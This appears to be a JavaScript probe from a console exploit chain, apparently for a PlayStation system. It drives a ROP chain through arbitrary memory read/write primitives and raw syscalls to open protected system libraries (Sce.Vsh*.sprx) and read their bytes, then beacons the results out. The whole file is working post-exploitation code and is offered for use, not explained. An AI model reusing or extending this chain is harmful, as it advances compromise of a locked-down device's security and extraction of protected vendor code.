// probe527 — page-cache managed-IL recon, corrected fds + deeper offsets.
//
// probe526 (run 1529) opened all three managed DLLs but read the wrong fds:
// the opens returned 5, 8 and 9, not 5/6/7, because the harness uses fds 6/7
// internally.  Only Sce.Vsh.dll.sprx (fd 5) was actually read; it is a SELF
// container (54 14 f5 ee at offset 0) with high-entropy bytes at 0x1000 and
// 0x10000.  This probe captures the real fd returns and reads all three files
// at 0/0x1000/0x10000/0x20000/0x40000/0x50000.
//
// READ-ONLY.  Look for MZ / BSJB / PE\0\0 (plaintext IL) vs high entropy.
const P527_BUF = 0x200;
const NAMES = [
  'Sce.Vsh.dll.sprx',
  'Sce.Vsh.Registry.dll.sprx',
  'Sce.Vsh.AppDbWrapper.dll.sprx',
];
const PREFIX = '/common_ex/lib/';
const OFFS = [0, 0x1000, 0x10000, 0x20000, 0x40000, 0x50000];
function qwords(str) {
  const bytes = [];
  for (let i = 0; i < str.length; i++) bytes.push(str.charCodeAt(i) & 0xff);
  const out = [];
  for (let i = 0; i < bytes.length; i += 8) {
    let v = 0n;
    for (let j = 0; j < 8; j++) {
      const b = i + j < bytes.length ? bytes[i + j] : 0;
      v |= BigInt(b) << BigInt(8 * j);
    }
    out.push(v);
  }
  return out;
}
function poc_prepare() {
  const bufs = [];
  for (let i = 0; i < NAMES.length * OFFS.length; i++) bufs.push(malloc(P527_BUF));
  globalThis.P527 = { pbuf: malloc(0x200), lenp: malloc(8), bufs, fds: [5, 8, 9] };
  for (let i = 0; i < 0x200; i++) write8(P527.pbuf + i, 0);
  write64(P527.lenp, 0x100);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const P = globalThis.P527;
  const { pbuf, lenp, bufs, fds } = P;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const ROUND = globalThis.POC_ROUND;
  const store = (addr, value) => ({
    raw: [t.pop_rax, value, t.pop_rdi, addr, t.store_rax],
  });
  if (ROUND === 0) {
    const calls = [];
    const rp = Number(t.errno_fn) - OFFSETS.lk_errno + 0x1c200; // randomized_path 602 stub
    calls.push({ address: rp, args: [0, pbuf, lenp], tag: 'rpath' });
    for (let n = 0; n < NAMES.length; n++) {
      const qs = qwords(PREFIX + NAMES[n] + '\0');
      for (let i = 0; i < qs.length; i++) calls.push(store(pbuf + 10 + i * 8, qs[i]));
      calls.push({ rax: 5, address: t.syscall_wrapper, args: [pbuf, 0, 0], tag: 'open' + n }); // open O_RDONLY
    }
    calls.push(ER);
    return calls;
  }
  if (ROUND === 1) {
    const calls = [];
    for (let n = 0; n < NAMES.length; n++) {
      const fd = fds[n];
      for (let oi = 0; oi < OFFS.length; oi++) {
        const off = OFFS[oi];
        const buf = bufs[n * OFFS.length + oi];
        calls.push({ rax: 0x1de, address: t.syscall_wrapper, args: [fd, off, 0], tag: `seek${n}_${off.toString(16)}` });
        calls.push({ rax: 3, address: t.syscall_wrapper, args: [fd, buf, P527_BUF], tag: `read${n}_${off.toString(16)}` });
      }
    }
    calls.push(ER);
    const out = [];
    for (let i = 0; i < bufs.length; i++) out.push({ tag: 'b' + i, addr: bufs[i], length: 0x80 });
    globalThis.PROBE_OUTPUTS = out;
    return calls;
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    // Calls: rpath, A stores (4), open0, B stores (6), open1, C stores (6), open2, errno.
    const fd0 = num(v[6]), fd1 = num(v[13]), fd2 = num(v[20]);
    if (fd0 >= 0 && fd1 >= 0 && fd2 >= 0) globalThis.P527.fds = [fd0, fd1, fd2];
    beacon('P527R', `fd0=${fd0}|fd1=${fd1}|fd2=${fd2}`);
    return false;
  }
  if (R === 1) {
    beacon('P527D', `r0=${num(v[2])}|r1=${num(v[4])}|r2=${num(v[6])}`);
    return false;
  }
  beacon('P527', 'managed-IL recon 2 done');
  return false;
}
function poc_finish() {}
